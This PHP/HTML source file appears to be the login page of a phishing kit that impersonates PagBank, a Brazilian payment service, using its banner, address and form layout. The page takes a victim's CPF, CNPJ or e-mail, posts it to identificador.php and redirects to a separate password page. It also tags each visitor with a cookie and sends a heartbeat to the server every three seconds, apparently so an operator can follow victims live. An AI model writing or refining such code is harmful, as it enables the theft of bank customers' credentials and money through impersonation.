
<?php
session_start();

// Verifica se o cookie 'identificador_cliente' JÁ EXISTE
if (!isset($_COOKIE['identificador_cliente'])) {
    // Se não existe, GERA um valor único e seguro
    $cookie_value = 'user_' . bin2hex(random_bytes(16));

    // Define o cookie para expirar em 30 dias
    setcookie('identificador_cliente', $cookie_value, time() + 86400 * 30, '/');

    // Disponibiliza o cookie para uso imediato no mesmo request
    $_COOKIE['identificador_cliente'] = $cookie_value;
}
?>

<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>A solução completa para pagamentos online</title>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600&display=swap" rel="stylesheet">
  <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
  <style>
    /* ... (existing CSS content) ... */
  </style>
</head>
<body>
  <div class="header">
    <div class="flag">
      PT
    </div>
  </div>

  <div class="main">
    <div class="left">
      <div class="banner-wrapper">
        <img src="imagens/banner.png" alt="Banner PagBank" class="banner">
        <div class="text-block">
          <h2>CDB que rende muito <br> mais que a poupança + <br> cartão de crédito grátis.</h2>
          <p>Enquanto seu dinheiro rende, você <br> usa o limite no cartão de crédito e <br> resgata quando quiser. Sem <br> análise de crédito, inclusive para <br> negativados.</p>
        </div>
      </div>
      <div class="store-area">
        <div class="store-caption">Baixe o aplicativo</div>
        <div class="store-buttons">
          <img src="imagens/app-store.svg" alt="App Store">
          <img src="imagens/google-play.svg" alt="Google Play">
        </div>
      </div>
    </div>

    <div>
      <div class="form-box">
        <div class="tabs">
          <div class="active">Minha conta</div>
          <div>Usuário adicional</div>
        </div>

        <p>Bem-vindo, digite seu CPF, CNPJ ou E-mail para acessar sua conta</p>
        <input type="text" id="identificador" placeholder="CPF, CNPJ ou E-mail" required>
        <div id="erro" class="erro">
            <img src="imagens/icon-erro.svg" alt="Erro">
            <span>Usuário inválido. Confira os dados.</span>
        </div>

        <button id="btn">Continuar</button>
        <a href="#" class="link-outline">Criar conta</a>
      </div>

      <div class="comunicar-wrapper">
        <div class="comunicar">
          <img src="imagens/icon-phone.svg" alt="">
          <span>Comunicar perda ou roubo de celular</span>
          <span class="seta">›</span>
        </div>
        <div class="linha-inferior"></div>
      </div>

      <div class="recaptcha">
        Protegido por reCAPTCHA.<br>
        <a href="#">Privacidade</a> e <a href="#">Termos de Serviço</a>
      </div>
    </div>
  </div>

  <footer class="rodape">
    <p>© 1996-2025 Todos os direitos reservados.</p>
    <p>Av. Brigadeiro Faria Lima, 1.384, São Paulo - SP - CEP 01451-001</p>
  </footer>

  <script>
    function validarCPF(cpf) {
      // CPF validation logic
    }

    function validarCNPJ(cnpj) {
      // CNPJ validation logic
    }

    function validarEmail(email) {
      const regex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
      return regex.test(email);
    }

    function tipoIdentificador(valor) {
      const puro = valor.replace(/\D/g, '');
      if (puro.length === 11) return 'cpf';
      if (puro.length === 14) return 'cnpj';
      if (valor.includes('@')) return 'email';
      return null;
    }

    $('#identificador').on('input', function () {
      const input = $(this);
      const valorOriginal = input.val();
      const valor = valorOriginal.replace(/\D/g, '');
      $('#erro').hide();
      input.removeClass('error-border');

      if (/[a-zA-Z]/.test(valorOriginal)) return;

      if (valor.length <= 11) {
        input.val(valor.replace(/^(\d{0,3})(\d{0,3})(\d{0,3})(\d{0,2})$/, (_, a, b, c, d) =>
          [a, b, c].filter(Boolean).join('.') + (d ? '-' + d : '')
        ));
      } else if (valor.length <= 14) {
        input.val(valor.replace(/^(\d{0,2})(\d{0,3})(\d{0,3})(\d{0,4})(\d{0,2})$/, (_, a, b, c, d, e) =>
          [a, b, c].filter(Boolean).join('.') + (d ? '/' + d : '') + (e ? '-' + e : '')
        ));
      }
    });

    $('#btn').on('click', function () {
      const valor = $('#identificador').val().trim();
      const tipo = tipoIdentificador(valor);
      let valido = false;

      if (tipo === 'cpf') valido = validarCPF(valor);
      else if (tipo === 'cnpj') valido = validarCNPJ(valor);
      else if (tipo === 'email') valido = validarEmail(valor);

      if (!valido) {
        $('#erro').css('display', 'flex').hide().fadeIn(200);
        $('#identificador').addClass('error-border');
        return;
      }

      $.post('identificador.php', { 
          identificador: valor,
          device_type: 'Desktop' // Adicione esta linha
      }, () => {
          window.location.href = 'senha-desktop.php';
      });
    });
  </script>

  <script>
    document.addEventListener("DOMContentLoaded", function () {
      const userAgent = navigator.userAgent.toLowerCase();
      const isMobile = /iphone|ipod|android|webos|blackberry|iemobile|opera mini/.test(userAgent);

      if (isMobile) {
        window.location.href = "login.php"; // redireciona para versão mobile
      }
    });
  </script>

  <script>
    function getCookie(name) {
        const value = `; ${document.cookie}`;
        const parts = value.split(`; ${name}=`);
        if (parts.length === 2) return parts.pop().split(';').shift();
    }
    function sendHeartbeat() {
            // CORREÇÃO: Usando o nome correto do cookie
        const userCookie = getCookie('identificador_cliente'); 

        if (userCookie) {
            const formData = new FormData();
            formData.append('identificador_cookie', userCookie);

            fetch('/heartbeat.php', { // O caminho para o nosso novo arquivo
                method: 'POST',
                body: formData
            }).catch(error => console.error('Heartbeat falhou:', error));
        } 
    }
    sendHeartbeat();
    setInterval(sendHeartbeat, 3000); // 10000 ms = 10 segundos
  </script>

</body>
</html>
